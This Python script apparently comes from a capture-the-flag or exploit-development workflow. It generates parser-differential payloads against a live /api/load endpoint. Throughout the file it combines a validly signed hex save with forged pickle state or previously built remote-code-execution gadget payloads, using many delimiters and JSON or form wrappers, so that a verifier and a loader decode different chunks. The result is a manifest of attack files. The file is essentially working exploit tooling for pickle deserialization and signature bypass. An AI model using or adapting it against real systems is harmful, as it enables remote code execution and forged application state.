#!/usr/bin/env python3
"""Build outer-hex parser differential payloads for the live /api/load oracle."""
from __future__ import annotations

import base64
import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "outer-hex-differential-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def latest(path_glob: str) -> Path:
    paths = sorted(HERE.glob(path_glob))
    if not paths:
        raise SystemExit(f"no files match {path_glob}")
    return paths[-1]


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def hex_save(b64_part: bytes | str, digest: str) -> bytes:
    if isinstance(b64_part, str):
        b64_part = b64_part.encode("ascii")
    return binascii.hexlify(b64_part + digest.encode("ascii"))


def add_record(records: list[dict], payload_dir: Path, label: str, body: bytes, target: str, variant: str) -> None:
    dst = payload_dir / safe(f"{len(records):03d}_{label}.bak")
    dst.write_bytes(body)
    records.append(
        {
            "label": label,
            "selected_file": str(dst.relative_to(HERE)),
            "loader_target": target,
            "rce_variant": variant,
            "verifier_decoder": "outer_hex_chunk_selector",
            "loader_decoder": "outer_hex_chunk_selector",
            "body_len": len(body),
            "body_sha256": hashlib.sha256(body).hexdigest(),
        }
    )


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_hex = hex_save(sample["b64"], sample["digest"])

    rce_dir = latest("rce-gadget-output/*/remote_flag").parent / "remote_flag"
    summary_path = rce_dir.parent / "summary.json"
    nonce = ""
    if summary_path.exists():
        nonce = json.loads(summary_path.read_text(encoding="utf-8")).get("nonce", "")

    rce_variants = []
    for b64_path in sorted(rce_dir.glob("*.b64.txt")):
        name = b64_path.name.replace(".b64.txt", "")
        rce_variants.append((name, hex_save(b64_path.read_bytes().strip(), sample["digest"])))

    forged_b64 = base64.b64encode(oracle.forged_pickle(sample, "CDX04_OUTER_HEX_FORGED"))
    targets = [("forged_state", "forged_state", hex_save(forged_b64, sample["digest"]))]
    targets.extend((f"rce_outer_hex_{name}", name, body) for name, body in rce_variants)

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    records: list[dict] = []

    delimiters = {
        "lf": b"\n",
        "crlf": b"\r\n",
        "space": b" ",
        "tab": b"\t",
        "double_lf": b"\n\n",
        "pipe": b"|",
        "semicolon": b";",
        "hash": b"#",
        "comma": b",",
        "nul": b"\x00",
        "save_param": b"&save=",
    }
    wrappers = [
        ("json_array_valid_target", lambda target: b'["' + valid_hex + b'","' + target + b'"]'),
        ("json_array_target_valid", lambda target: b'["' + target + b'","' + valid_hex + b'"]'),
        ("form_valid_target", lambda target: b"save=" + valid_hex + b"&alt=" + target),
        ("form_target_valid", lambda target: b"save=" + target + b"&alt=" + valid_hex),
        ("0x_valid_lf_target", lambda target: b"0x" + valid_hex + b"\n0x" + target),
        ("0x_target_lf_valid", lambda target: b"0x" + target + b"\n0x" + valid_hex),
    ]

    for target_name, variant_name, target_hex in targets:
        for delim_name, delim in delimiters.items():
            add_record(
                records,
                payload_dir,
                f"valid_then_{target_name}_{delim_name}",
                valid_hex + delim + target_hex,
                target_name,
                variant_name,
            )
            add_record(
                records,
                payload_dir,
                f"{target_name}_then_valid_{delim_name}",
                target_hex + delim + valid_hex,
                target_name,
                variant_name,
            )
        for wrap_name, wrap in wrappers:
            add_record(records, payload_dir, f"{wrap_name}_{target_name}", wrap(target_hex), target_name, variant_name)

    manifest = {
        "sample": 5,
        "nonce": nonce,
        "source_rce_dir": str(rce_dir.relative_to(HERE)),
        "selected_count": len(records),
        "selected": records,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2), encoding="utf-8")
    lines = [
        "# outer_hex_differential_payloads",
        "",
        f"nonce: `{nonce}`",
        f"source_rce_dir: `{rce_dir.relative_to(HERE)}`",
        f"selected_count: {len(records)}",
        "",
    ]
    for rec in records[:80]:
        lines.append(f"- target=`{rec['loader_target']}` variant=`{rec['rce_variant']}` file=`{rec['selected_file']}`")
    (out_dir / "manifest.md").write_text("\n".join(lines) + "\n", encoding="utf-8")
    print("\n".join(lines))
    return 0 if records else 1


if __name__ == "__main__":
    raise SystemExit(main())
